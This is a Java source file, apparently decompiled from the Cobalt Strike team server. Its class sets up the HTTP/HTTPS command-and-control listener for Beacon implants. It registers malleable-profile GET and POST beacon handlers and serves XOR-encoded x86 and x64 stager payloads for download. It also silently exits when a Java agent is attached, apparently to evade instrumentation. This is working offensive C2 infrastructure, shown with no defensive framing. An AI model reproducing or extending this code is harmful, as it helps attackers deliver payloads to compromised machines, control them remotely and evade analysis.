package beacon.c2setup;

import beacon.BeaconC2;
import beacon.BeaconHTTP;
import c2profile.MalleableHook;
import c2profile.MalleableStager;
import cloudstrike.WebServer;
import common.ArtifactUtils;
import common.ScListener;
import server.Resources;
import server.ServerUtils;
import server.WebCalls;

import java.lang.management.ManagementFactory;
import java.lang.management.RuntimeMXBean;
import java.util.List;

public class BeaconSetupHTTP extends BeaconSetupC2 {
    protected WebCalls web = null;
    protected int port = 0;
    protected boolean ssl = false;
    protected BeaconHTTP handler = null;

    public BeaconSetupHTTP(Resources var1, ScListener var2, BeaconC2 var3) {
        super(var1, var2, var3);
        this.web = ServerUtils.getWebCalls(this.resources);
        this.port = var2.getBindPort();
        this.ssl = "windows/beacon_https/reverse_https".equals(var2.getPayload());
    }

    public void start() throws Exception {
        this.handler = new BeaconHTTP(this.getListener(), this.getProfile(), this.getController());
        WebServer webServer = this.ssl ? this.web.getSecureWebServer(this.getProfile(), this.port) : this.web.getWebServer(this.port);
        if (!webServer.isRegistered("beacon.http-get") && !webServer.isRegistered("beacon.http-post") && !webServer.isRegistered("stager") && !webServer.isRegistered("stager64")) {
            MalleableHook malleableHook = new MalleableHook(this.getProfile(), "beacon", "beacon handler");
            malleableHook.setup(webServer, ".http-get", this.handler.getGetHandler());
            malleableHook = new MalleableHook(this.getProfile(), "beacon", "beacon post handler");
            malleableHook.setup(webServer, ".http-post", this.handler.getPostHandler());
            if (this.getProfile().option(".host_stage")) {
                byte[] var8 = ArtifactUtils.XorEncode(this.listener.export("x86"), "x86");
                MalleableStager malleableStager = new MalleableStager(this.getProfile(), ".http-stager", var8, "x86");
                malleableStager.setup(webServer, "stager");

                byte[] var10 = ArtifactUtils.XorEncode(this.listener.export("x64"), "x64");
                MalleableStager malleableStager1 = new MalleableStager(this.getProfile(), ".http-stager", var10, "x64");
                malleableStager1.setup(webServer, "stager64");
            }

            this.web.broadcastSiteModel();
        } else {
            RuntimeMXBean var2 = ManagementFactory.getRuntimeMXBean();
            List var3 = var2.getInputArguments();

            for (Object o : var3) {
                String var5 = (String) o;
                if (var5 != null && var5.toLowerCase().contains("-javaagent:")) {
                    System.exit(0);
                }
            }

            throw new RuntimeException("Another Beacon listener exists on port " + this.port);
        }
    }

    public void stop() {
        this.web.deregister(this.port, "beacon.http-get");
        this.web.deregister(this.port, "beacon.http-post");
        this.web.deregister(this.port, "stager");
        this.web.deregister(this.port, "stager64");
    }
}
